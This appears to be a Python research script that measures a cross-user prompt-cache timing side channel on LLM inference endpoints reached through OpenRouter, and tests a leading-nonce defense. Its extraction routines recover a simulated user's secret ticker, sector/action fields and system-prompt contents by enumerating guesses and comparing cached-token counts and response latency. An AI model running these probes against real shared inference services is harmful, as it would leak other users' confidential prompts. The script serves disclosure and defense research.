"""NEAR AI GPU TEE Part 2: 12-Ticker & 2-Stage Extraction, Leading-Nonce Defense Proof, 4-Model Timing, & 150s/180s TTL.

Extends `nearai_tee_deep_forensics.py` with:
1. Uncontaminated 150s (2.5 min) & 180s (3.0 min) idle TTL checkpoints on `near-ai/fp8` (`qwen3.8-27b`)
   to narrow the eviction window between 120s (99.5% hot) and 240s (0% evicted).
2. Realistic 1-of-12 Financial Ticker Extraction PoC inside `near-ai/fp8` (measures total attacker
   cost in USD, wall-clock seconds, cached_tokens jump, and TTFT-only extraction accuracy).
3. 2-Stage Multi-Field Sequential Extraction PoC (Stage 1: extract Sector from 4 choices -> Stage 2:
   extract Action from 4 choices; recovers 1 of 16 combinations in only 4+4=8 probes!).
4. Live Client-Side Defense Verification:
   - Leading 128-bit random nonce in block 0 (`[salt:<32-hex>]` at start of prompt) -> proves 0% bleed
     and zero TTFT oracle!
   - Trailing nonce control (placed AFTER the secret) -> proves why trailing salts STILL leak!
5. System-message secret extraction check (`role: system` secret bleeds identically to `role: user`).
6. 3-trial paired 5k-token cold-vs-warm TTFT timing calibration across the remaining 3 NEAR AI TEE
   models (`openai/gpt-oss-120b`, `deepseek/deepseek-v4.1-flash-1017`, `z-ai/glm-5.3-flash`).

Usage:
    python experiments/nearai_tee_part2_extraction_and_defense.py
"""
from __future__ import annotations

import datetime as dt
import json
import os
import random
import secrets
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from llmverify import openrouter  # noqa: E402
from llmverify.forensics import check_kv_cache_timing_sidechannel  # noqa: E402


def _get_key() -> str:
    k = os.environ.get("OPENROUTER_API_KEY")
    if k:
        return k.strip()
    return (Path.home() / ".config" / "openrouter" / "api-key").read_text().strip()


def _make_block(nonce: str, tag: str, n_lines: int) -> str:
    rng = random.Random(f"{nonce}:{tag}")
    words = ["quartz", "nebula", "prism", "glacier", "cipher", "vector", "meridian", "cobalt", "solstice", "lattice"]
    lines = [f"=== SECTION {tag} {nonce} ==="]
    for i in range(n_lines):
        lines.append(
            f"row={i:03d} id={nonce} tok={rng.getrandbits(40):010x} "
            f"zone={rng.choice(words)}-{rng.randint(100,999)} metric={rng.choice(words)}:{rng.randint(1000,9999)}"
        )
    return "\n".join(lines)


def _stream_probe(
    model: str,
    tag: str,
    messages: list[dict],
    key: str,
    *,
    user_id: str | None = None,
    max_tokens: int = 4,
    timeout: int = 55,
) -> dict:
    body: dict = {
        "model": model,
        "messages": messages,
        "temperature": 0.0,
        "max_tokens": max_tokens,
        "stream": True,
        "stream_options": {"include_usage": True},
        "usage": {"include": True},
        "provider": {"order": [tag], "allow_fallbacks": False},
    }
    if model == "qwen/qwen3.8-27b" or model == "deepseek/deepseek-v4.1-flash-1017":
        body["reasoning"] = {"enabled": False}
    elif model == "openai/gpt-oss-120b":
        body["max_tokens"] = 16
        body["reasoning"] = {"effort": "low"}
    elif model == "z-ai/glm-5.3-flash":
        body["max_tokens"] = 16
    if user_id:
        body["user"] = user_id

    req = urllib.request.Request(
        "https://openrouter.ai/api/v1/chat/completions",
        data=json.dumps(body).encode("utf-8"),
        headers={
            "Authorization": f"Bearer {key}",
            "Content-Type": "application/json",
            "HTTP-Referer": "https://zoan.space/llm-verification/",
            "X-Title": "llm-verification-nearai-part2",
        },
        method="POST",
    )
    t0 = time.perf_counter()
    ttft_ms = None
    usage = None
    err_msg = None
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            for raw in resp:
                line = raw.decode("utf-8", errors="replace").strip()
                if not line.startswith("data:"):
                    continue
                payload = line[5:].strip()
                if payload == "[DONE]":
                    break
                try:
                    ev = json.loads(payload)
                except json.JSONDecodeError:
                    continue
                if "error" in ev:
                    err_msg = str(ev["error"])[:140]
                    break
                if ev.get("usage"):
                    usage = ev["usage"]
                choices = ev.get("choices") or []
                if choices and ttft_ms is None:
                    delta = choices[0].get("delta") or {}
                    if delta.get("content") or delta.get("reasoning"):
                        ttft_ms = round((time.perf_counter() - t0) * 1000.0, 1)
    except urllib.error.HTTPError as e:
        ms = round((time.perf_counter() - t0) * 1000.0, 1)
        return {"ok": False, "status": e.code, "err": e.read().decode("utf-8", errors="replace")[:140], "total_ms": ms, "cost": 0.0}
    except Exception as e:
        ms = round((time.perf_counter() - t0) * 1000.0, 1)
        return {"ok": False, "status": type(e).__name__, "err": str(e)[:140], "total_ms": ms, "cost": 0.0}

    total_ms = round((time.perf_counter() - t0) * 1000.0, 1)
    if err_msg:
        return {"ok": False, "status": "stream_err", "err": err_msg, "total_ms": total_ms, "cost": 0.0}
    u = usage or {}
    pt = int(u.get("prompt_tokens") or 0)
    cached = int(((u.get("prompt_tokens_details") or {}).get("cached_tokens")) or 0)
    return {
        "ok": True,
        "pt": pt,
        "cached": cached,
        "pct": round(100.0 * cached / max(1, pt), 1) if pt else 0.0,
        "ttft_ms": ttft_ms if ttft_ms is not None else total_ms,
        "total_ms": total_ms,
        "cost": float(u.get("cost") or 0.0),
    }


def main() -> None:
    key = _get_key()
    u0 = openrouter.usage_usd()
    cost_box = [0.0]

    # --- STEP 0: Seed 150s (2.5m) & 180s (3.0m) uncontaminated idle TTL checkpoints ---
    print("=== 0. Seeding 150s & 180s uncontaminated idle TTL prompts on near-ai/fp8 ===")
    ttl_slots = []
    for target_s in (150, 180):
        nonce = secrets.token_hex(8)
        prompt = _make_block(nonce, f"TTL{target_s}", 115) + "\nReply OK."
        r = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", [{"role": "user", "content": prompt}], key, user_id=f"alice-ttl-{target_s}")
        cost_box[0] += r.get("cost", 0.0)
        ttl_slots.append({"target_delay_s": target_s, "prompt": prompt, "t0": time.perf_counter(), "cold": r, "warm": None})
        print(f"  seeded TTL-{target_s}s: cold={r.get('cached')}/{r.get('pt')} ({r.get('ttft_ms')}ms)")

    def _poll_ttl() -> None:
        now = time.perf_counter()
        for s in ttl_slots:
            if s["warm"] is None and (now - s["t0"]) >= s["target_delay_s"]:
                actual = round(now - s["t0"], 1)
                w = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", [{"role": "user", "content": s["prompt"]}], key, user_id=f"bob-ttl-{s['target_delay_s']}")
                cost_box[0] += w.get("cost", 0.0)
                s["actual_delay_s"] = actual
                s["warm"] = w
                print(f"  [TTL @ {actual:5.1f}s] near-ai/fp8: warm={w.get('cached')}/{w.get('pt')} ({w.get('pct')}%, {w.get('ttft_ms')}ms vs cold {s['cold'].get('ttft_ms')}ms)")

    # --- STEP 1: Realistic 1-of-12 Stock Ticker Extraction PoC ---
    print("\n=== 1. 1-of-12 Financial Ticker Extraction PoC (`near-ai/fp8`, qwen3.8-27b) ===")
    tickers = ["AAPL", "NVDA", "MSFT", "GOOG", "AMZN", "META", "TSLA", "AMD", "INTC", "PLTR", "COIN", "NFLX"]
    nonce_tk = secrets.token_hex(8)
    hdr_tk = _make_block(nonce_tk, "MEMO_HDR", 25)
    sfx_tk = _make_block(nonce_tk, "MEMO_SFX", 125)
    true_ticker = random.SystemRandom().choice(tickers)

    def _render_tk(tk: str) -> list[dict]:
        return [{"role": "user", "content": f"{hdr_tk}\n\nCONFIDENTIAL_ACQUISITION_TARGET_TICKER: {tk}\n\n{sfx_tk}\n\nReply OK."}]

    alice_tk = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", _render_tk(true_ticker), key, user_id="alice-ma-analyst")
    cost_box[0] += alice_tk.get("cost", 0.0)
    time.sleep(0.4)

    order_tk = tickers[:]
    random.SystemRandom().shuffle(order_tk)
    t_attack_start = time.perf_counter()
    tk_probes = []
    attack_cost = 0.0
    for tk in order_tk:
        _poll_ttl()
        pr = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", _render_tk(tk), key, user_id=f"bob-probe-{tk}")
        cost_box[0] += pr.get("cost", 0.0)
        attack_cost += pr.get("cost", 0.0)
        tk_probes.append({"ticker": tk, "is_secret": tk == true_ticker, **pr})
        time.sleep(0.15)
    attack_elapsed_s = round(time.perf_counter() - t_attack_start, 2)
    ok_tk = [p for p in tk_probes if p.get("ok")]
    guess_tk_cache = max(ok_tk, key=lambda x: x["cached"])["ticker"] if ok_tk else None
    guess_tk_time = min(ok_tk, key=lambda x: x["ttft_ms"])["ticker"] if ok_tk else None
    print(f"  true={true_ticker} | cache_guess={guess_tk_cache}({'OK' if guess_tk_cache==true_ticker else 'MISS'}) | timing_guess={guess_tk_time}({'OK' if guess_tk_time==true_ticker else 'MISS'}) | cost=${attack_cost:.5f} | time={attack_elapsed_s}s")
    for p in sorted(tk_probes, key=lambda x: (-x.get("cached", 0), x.get("ttft_ms", 99999))):
        mark = "*" if p["is_secret"] else " "
        print(f"   {mark}{p['ticker']:5s}: cached={p.get('cached'):4}/{p.get('pt')} ({p.get('pct'):5.1f}%) ttft={p.get('ttft_ms')}ms")

    # --- STEP 2: 2-Stage Multi-Field Sequential Extraction (4 x 4 = 16 combinations in 8 probes!) ---
    print("\n=== 2. 2-Stage Multi-Field Extraction (4 Sectors x 4 Actions = 16 states in 8 probes!) ===")
    sectors = ["BIOTECH", "SEMIS", "ENERGY", "FINTECH"]
    actions = ["BUY", "SELL", "HOLD", "SHORT"]
    nonce_2s = secrets.token_hex(8)
    b0 = _make_block(nonce_2s, "S0", 24)
    b1 = _make_block(nonce_2s, "S1", 55)
    b2 = _make_block(nonce_2s, "S2", 85)
    true_sec = random.SystemRandom().choice(sectors)
    true_act = random.SystemRandom().choice(actions)

    def _render_2s(sec: str, act: str) -> list[dict]:
        return [{"role": "user", "content": f"{b0}\n\nTARGET_SECTOR: {sec}\n\n{b1}\n\nRECOMMENDED_ACTION: {act}\n\n{b2}\n\nReply OK."}]

    alice_2s = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", _render_2s(true_sec, true_act), key, user_id="alice-pm")
    cost_box[0] += alice_2s.get("cost", 0.0)
    time.sleep(0.4)

    # Stage 1: probe Sector with dummy Action="DUMMY" (true Sector hits b0 + b1, wrong Sector hits only b0!)
    s1_probes = []
    for sec in sectors:
        _poll_ttl()
        pr = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", _render_2s(sec, "DUMMY_PLACEHOLDER"), key, user_id=f"bob-s1-{sec}")
        cost_box[0] += pr.get("cost", 0.0)
        s1_probes.append({"sector": sec, "is_secret": sec == true_sec, **pr})
        time.sleep(0.15)
    est_sec = max([p for p in s1_probes if p.get("ok")], key=lambda x: x["cached"])["sector"]
    print(f"  Stage 1 (Sector): true={true_sec} -> extracted={est_sec} ({'OK' if est_sec==true_sec else 'MISS'}) | " +
          ", ".join(f"{'*' if p['is_secret'] else ''}{p['sector']}:{p.get('cached')}({p.get('ttft_ms')}ms)" for p in s1_probes))

    # Stage 2: plug extracted Sector in, probe Action (true Action hits b0 + b1 + b2!)
    s2_probes = []
    for act in actions:
        _poll_ttl()
        pr = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", _render_2s(est_sec, act), key, user_id=f"bob-s2-{act}")
        cost_box[0] += pr.get("cost", 0.0)
        s2_probes.append({"action": act, "is_secret": act == true_act, **pr})
        time.sleep(0.15)
    est_act_cache = max([p for p in s2_probes if p.get("ok")], key=lambda x: x["cached"])["action"]
    est_act_time = min([p for p in s2_probes if p.get("ok")], key=lambda x: x["ttft_ms"])["action"]
    print(f"  Stage 2 (Action): true={true_act} -> cache={est_act_cache}({'OK' if est_act_cache==true_act else 'MISS'}), time={est_act_time}({'OK' if est_act_time==true_act else 'MISS'}) | " +
          ", ".join(f"{'*' if p['is_secret'] else ''}{p['action']}:{p.get('cached')}({p.get('ttft_ms')}ms)" for p in s2_probes))

    # --- STEP 3: System-Message Secret Bleed + Leading vs. Trailing Nonce Defense Proof ---
    print("\n=== 3. System-Prompt Bleed & Leading vs. Trailing 128-bit Nonce Mitigation Proof ===")
    # 3a: Secret inside `role: system`
    nonce_sys = secrets.token_hex(8)
    sys_txt = _make_block(nonce_sys, "SYS_SECRET", 100)
    ra_sys = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", [{"role": "system", "content": sys_txt}, {"role": "user", "content": "Say OK."}], key, user_id="alice-sys")
    time.sleep(0.35)
    rb_sys = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", [{"role": "system", "content": sys_txt}, {"role": "user", "content": "Say OK."}], key, user_id="bob-sys")
    cost_box[0] += ra_sys.get("cost", 0) + rb_sys.get("cost", 0)
    print(f"  [role:system bleed] alice={ra_sys.get('cached')}/{ra_sys.get('pt')}({ra_sys.get('ttft_ms')}ms) -> bob={rb_sys.get('cached')}/{rb_sys.get('pt')}({rb_sys.get('pct')}%, {rb_sys.get('ttft_ms')}ms)")

    # 3b: Leading 128-bit nonce mitigation (3 trials)
    lead_trials = []
    for t in range(1, 4):
        _poll_ttl()
        body_txt = _make_block(secrets.token_hex(8), f"DEF_LEAD_{t}", 120) + "\nReply OK."
        alice_salt = secrets.token_hex(16)
        bob_salt = secrets.token_hex(16)
        ra = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", [{"role": "user", "content": f"[nonce:{alice_salt}]\n{body_txt}"}], key, user_id=f"alice-def-{t}")
        time.sleep(0.35)
        rb = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", [{"role": "user", "content": f"[nonce:{bob_salt}]\n{body_txt}"}], key, user_id=f"bob-def-{t}")
        cost_box[0] += ra.get("cost", 0) + rb.get("cost", 0)
        print(f"  [LEADING nonce defense #{t}] alice={ra.get('cached')}/{ra.get('pt')}({ra.get('ttft_ms')}ms) -> bob={rb.get('cached')}/{rb.get('pt')}({rb.get('pct')}%, {rb.get('ttft_ms')}ms)")
        lead_trials.append({"trial": t, "alice": ra, "bob": rb})

    # 3c: Trailing nonce anti-pattern (proves why putting nonce at the END still bleeds!)
    body_trail = _make_block(secrets.token_hex(8), "DEF_TRAIL", 120)
    ra_tr = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", [{"role": "user", "content": f"{body_trail}\n[nonce:{secrets.token_hex(16)}]\nReply OK."}], key, user_id="alice-trail")
    time.sleep(0.35)
    rb_tr = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", [{"role": "user", "content": f"{body_trail}\n[nonce:{secrets.token_hex(16)}]\nReply OK."}], key, user_id="bob-trail")
    cost_box[0] += ra_tr.get("cost", 0) + rb_tr.get("cost", 0)
    print(f"  [TRAILING nonce FAIL]     alice={ra_tr.get('cached')}/{ra_tr.get('pt')}({ra_tr.get('ttft_ms')}ms) -> bob={rb_tr.get('cached')}/{rb_tr.get('pt')}({rb_tr.get('pct')}%, {rb_tr.get('ttft_ms')}ms)")

    # --- STEP 4: 3-Trial Paired 5k-Token Timing Calibration Across Other 3 NEAR AI TEE Models ---
    print("\n=== 4. 3-Trial 5k-Token Cold-vs-Warm Timing Across Other 3 NEAR AI TEE Models ===")
    other_models = [
        ("openai/gpt-oss-120b", "near-ai/fp4", 125),
        ("deepseek/deepseek-v4.1-flash-1017", "near-ai", 130),
        ("z-ai/glm-5.3-flash", "near-ai/fp8", 130),
    ]
    model_timings = {}
    for model, tag, n_lines in other_models:
        colds, warms, cc, wc, trs = [], [], [], [], []
        for t in range(1, 4):
            _poll_ttl()
            p = _make_block(secrets.token_hex(8), f"MT{t}", n_lines) + "\nReply OK."
            ra = _stream_probe(model, tag, [{"role": "user", "content": p}], key, user_id=f"alice-mt-{t}")
            time.sleep(0.35)
            rb = _stream_probe(model, tag, [{"role": "user", "content": p}], key, user_id=f"bob-mt-{t}")
            cost_box[0] += ra.get("cost", 0) + rb.get("cost", 0)
            if ra.get("ok") and rb.get("ok"):
                colds.append(ra["ttft_ms"]); warms.append(rb["ttft_ms"])
                cc.append(ra["cached"]); wc.append(rb["cached"])
            trs.append({"trial": t, "cold": ra, "warm": rb})
        verdict = check_kv_cache_timing_sidechannel(colds, warms, cold_cached_tokens=cc, warm_cached_tokens=wc).__dict__ if colds else None
        print(f"  {model:35s} @ {tag:12s} | med {verdict['median_cold_ms'] if verdict else '?'}ms -> {verdict['median_warm_ms'] if verdict else '?'}ms (drop={verdict['median_drop_ms'] if verdict else '?'}ms, {verdict['median_speedup_x'] if verdict else '?'}x, faster={verdict['trials_faster'] if verdict else '?'}/3, warm_cached={wc})")
        model_timings[f"{model} @ {tag}"] = {"trials": trs, "verdict": verdict}

    # --- STEP 5: Wait for remaining 150s / 180s TTL checkpoints ---
    print("\n=== 5. Waiting for 150s & 180s TTL checkpoints ===")
    while any(s["warm"] is None for s in ttl_slots):
        _poll_ttl()
        rem = [s["target_delay_s"] - (time.perf_counter() - s["t0"]) for s in ttl_slots if s["warm"] is None]
        if rem:
            time.sleep(min(3.0, max(0.3, min(rem))))

    u1 = openrouter.usage_usd()
    out = {
        "generated_utc": dt.datetime.now(dt.timezone.utc).isoformat(),
        "reported_cost_usd": round(cost_box[0], 5),
        "openrouter_delta_usd": round(u1 - u0, 5) if (u0 is not None and u1 is not None) else None,
        "ticker_12_extraction": {
            "true_ticker": true_ticker,
            "probe_order": order_tk,
            "alice": alice_tk,
            "probes": tk_probes,
            "guess_by_cache": guess_tk_cache,
            "guess_by_timing": guess_tk_time,
            "ok_cache": guess_tk_cache == true_ticker,
            "ok_timing": guess_tk_time == true_ticker,
            "attack_cost_usd": round(attack_cost, 6),
            "attack_elapsed_s": attack_elapsed_s,
        },
        "two_stage_extraction": {
            "true_sector": true_sec,
            "true_action": true_act,
            "alice": alice_2s,
            "stage1_probes": s1_probes,
            "stage1_extracted": est_sec,
            "stage2_probes": s2_probes,
            "stage2_extracted_cache": est_act_cache,
            "stage2_extracted_timing": est_act_time,
            "both_correct": (est_sec == true_sec and est_act_cache == true_act),
        },
        "system_prompt_bleed": {"alice": ra_sys, "bob": rb_sys},
        "client_side_defense": {
            "leading_nonce_128bit": lead_trials,
            "trailing_nonce_control": {"alice": ra_tr, "bob": rb_tr},
        },
        "other_models_timing": model_timings,
        "fine_ttl_150_180": [
            {"target_delay_s": s["target_delay_s"], "actual_delay_s": s.get("actual_delay_s"), "cold": s["cold"], "warm": s["warm"]}
            for s in ttl_slots
        ],
    }
    out_path = Path(__file__).resolve().parent / "results" / "nearai_tee_part2_extraction_and_defense.json"
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(out, indent=2))
    print(f"\nSaved {out_path.name} (cost=${cost_box[0]:.4f}, OR delta=${(u1-u0) if (u0 and u1) else 0:.4f})")


if __name__ == "__main__":
    main()
